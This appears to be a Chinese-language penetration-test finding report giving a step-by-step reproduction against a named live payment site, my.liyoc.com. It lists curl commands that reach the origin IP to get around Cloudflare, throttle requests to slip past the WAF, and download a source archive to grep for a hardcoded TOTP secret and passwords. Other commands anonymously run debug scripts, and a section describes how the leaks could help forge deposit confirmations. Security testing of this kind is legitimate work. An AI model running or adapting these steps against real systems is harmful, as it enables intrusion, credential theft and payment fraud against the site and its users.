# my.liyoc.com /main/ Apache 目录索引 → 源码包 + 调试脚本 + 硬编码 TOTP secret + 链上侦测 TS 源码

来源：task#238 / finding_id=3259（confirmed, high，读侧全集）+ finding_id=3406（confirmed, medium，test.php 内容定性）
实例：https://my.liyoc.com（Apache + PHP；Cloudflare 前置，源站 216.106.186.112 未做回源白名单）

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Session；全部只读 GET。
- 必须 `curl -sk --noproxy '*'` 直连；被 CF 边缘 403/挑战时改用
  `--connect-to my.liyoc.com:443:216.106.186.112:443` 直连源站（响应头无 cf-ray 即绕开成功）。
- **串行 ≥2s，不要并发**（该站 WAF 对连发敏感）。
- `/main/` 少尾斜杠会 301，zip 名带随机前缀必须从索引页现取。

## 2. 步骤 1 — 主判据：目录索引
```bash
H='https://my.liyoc.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -D - "$H/main/" -o main_idx.html
grep -oE 'href="[^"]+"' main_idx.html | sort -u | head -50
```
命中：200 + text/html 的 `Index of /main`，列出
`xxxxxxxx-misc-functions.zip`、`test.php`、`test-decrypt-php.php`、`test-encrypt-php.php`、`g-auth-gen.php`、`redis-test.php`、`sspc/`、`services/`、`connection.php` 等。

## 3. 步骤 2 — 源码包（只下不发）
```bash
ZIP=$(grep -oE '[A-Za-z0-9_.-]*misc-functions\.zip' main_idx.html | head -1)
curl -sk --noproxy '*' -A "$UA" -o "$ZIP" "$H/main/$ZIP" && ls -l "$ZIP"
unzip -o -q "$ZIP" -d zipsrc && grep -rInE 'secret|otp|passwd|password' zipsrc | head -30
```
命中：200 / 约 5.4KB / `application/zip`，解包后可读到**硬编码 TOTP secret**（形如 `$secret = 'PVPEQ2RQ...'`，值随构建变化须现取并脱敏）、资金流水相关 SQL、`$_SESSION` 键名常量。

## 4. 步骤 3 — 调试脚本逐个匿名执行（判据是"回显业务结果"，不是 200）
```bash
for p in test.php test-decrypt-php.php test-encrypt-php.php g-auth-gen.php redis-test.php; do
  curl -sk --noproxy '*' -A "$UA" -o "out_$p" -w "$p %{http_code} %{size_download}\n" "$H/main/$p"
done
```
| 路径 | 实测 | 说明 |
|---|---|---|
| `test.php` | 200 / **19837B** | 原样输出源码（无 PHP 执行、无登录挑战）。正文首段即内部「链上充值侦测」服务的 **TypeScript** 源码：`async recordOnchainDetection(params: { txid: string; from_address: string; to_address: string; amount: string; block_height?: number \| null; block_timestamp?: number \| n...` ⇒ 泄露该服务的字段契约与参数结构 |
| `test-decrypt-php.php` | 200 | 回显 `Encrypted` / `Decrypted` 明文对 ⇒ 解密工具可匿名用（等于把加密算法与密钥用法交出来） |
| `test-encrypt-php.php` | 200 | 同上，可离线构造合法密文 |
| `g-auth-gen.php` | 200 / 383B | 每次刷新生成新 base32 secret + `otpauth://totp/Liyoc:dev2@<redacted-domain>` |
| `redis-test.php` | 200 | 回显 `Lock acquired for merchant:wallet_debit:123` ⇒ Redis 连接与加锁键可被匿名触发 |

## 4b. 为什么 19837B 值得单列（危害链）
- 该文件本应是开发自测脚本，却被留在 Web 根下且**不执行 PHP 而原样输出内容**，把内部链上充值侦测服务的字段契约（txid / from_address / to_address / amount / block_height / block_timestamp）交给任意匿名访问者。
- 可与同站零鉴权支付流水导出（payments 表 145 行，含 payment_uid / 收款钱包地址 / 金额，见 kb#28863）拼接：拿到字段契约后即可构造与真实充值**同构**的报文去打下游侦测端点，为伪造到账/充值确认提供字段级情报。
- 同目录还有 test-encrypt / test-decrypt / redis-test / g-auth-gen，属系统性「调试脚本残留在生产」，非单点。

## 5. 判据汇总（三条）
1. `/main/` 返回 Apache `Index of` 且能枚举出 zip/php（目录索引成立）；
2. zip 可下载并解出硬编码 TOTP secret / SQL / session 键名（源码泄露成立）；
3. 至少一个 `test-*.php` 匿名 GET 回显业务内容（不是 200 空页、不是 403）；`test.php` 的判据是**正文为源码文本**（`async ...` / `function` / `<?php` 之类），且长度稳定在 19837B。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 301 | 少了尾斜杠 |
| 403 / CF 挑战页 | 边缘拦了；换 `--connect-to <host>:443:<源站IP>:443` 直连源站；仍 403 则回源已做白名单 |
| 403 且 body 是 CF 页 | 未绕开 CF；确认响应头无 cf-ray 再判断 |
| zip 404 | 前缀随机，必须从索引页 grep 现取，不要抄历史名 |
| 200 但 body 是 SPA 兜底 | 打错 vhost；确认是 `my.liyoc.com` 而不是主域 |
| 连接被重置 | WAF 对连发敏感；串行 ≥2s |
| 000 / 空 | 没加 `--noproxy '*'` |
| test.php 返回 0 字节或 404 | 该环境已清理调试脚本；本条不成立（证伪条件） |

## 7. 影响与边界（如实）
- 成立：源码包 + 调试脚本 + TOTP 生成器 + Redis 测试器 + 链上侦测字段契约**全部匿名可用**，等于把后台加密契约、会话键名、资金流水 SQL、充值侦测报文结构与二次验证原料一并交出。
- 边界：`g-auth-gen.php` 只证明"可匿名生成密钥/页面形态"，**未**完成绑定与登录验证；zip 内 secret 未用于实际生成有效二次验证码；未用泄露契约对下游充值接口发起任何写请求（避免资金侧副作用）；未枚举同目录其它自测脚本的完整返回值。
- 纪律：源码与 secret 只记录形态，不把真实值写进报告；只读，不向目标写入。